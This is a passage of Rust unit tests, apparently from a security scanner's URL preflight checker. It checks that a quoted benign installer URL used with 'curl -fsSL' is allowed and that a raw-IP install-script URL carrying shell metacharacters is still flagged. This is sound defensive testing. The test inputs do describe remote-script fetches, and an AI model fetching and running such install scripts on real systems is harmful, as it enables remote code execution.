        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // CR10: a benign URL with `&`/`;`/space must not produce shell-syntax
        // findings once quoted into `curl -fsSL '<url>'`.
        let url = "https://get.example-tool.sh/install.sh?ref=a&v=1;x y";
        let (verdict, _policy) = preflight_url(url, None, false);
        assert_eq!(
            verdict.action,
            Action::Allow,
            "a quoted benign installer URL must not raise shell-syntax findings: {:?}",
            verdict.findings,
        );
    }

    #[test]
    fn preflight_url_quoting_preserves_real_detection() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // Quoting must not hide a raw-IP URL that also carries shell metacharacters.
        let (verdict, _policy) =
            preflight_url("http://203.0.113.5/install.sh?a=1&b=2", None, false);
        assert!(
            verdict.action != Action::Allow,
            "quoting must not suppress a raw-IP finding"
        );
    }
}
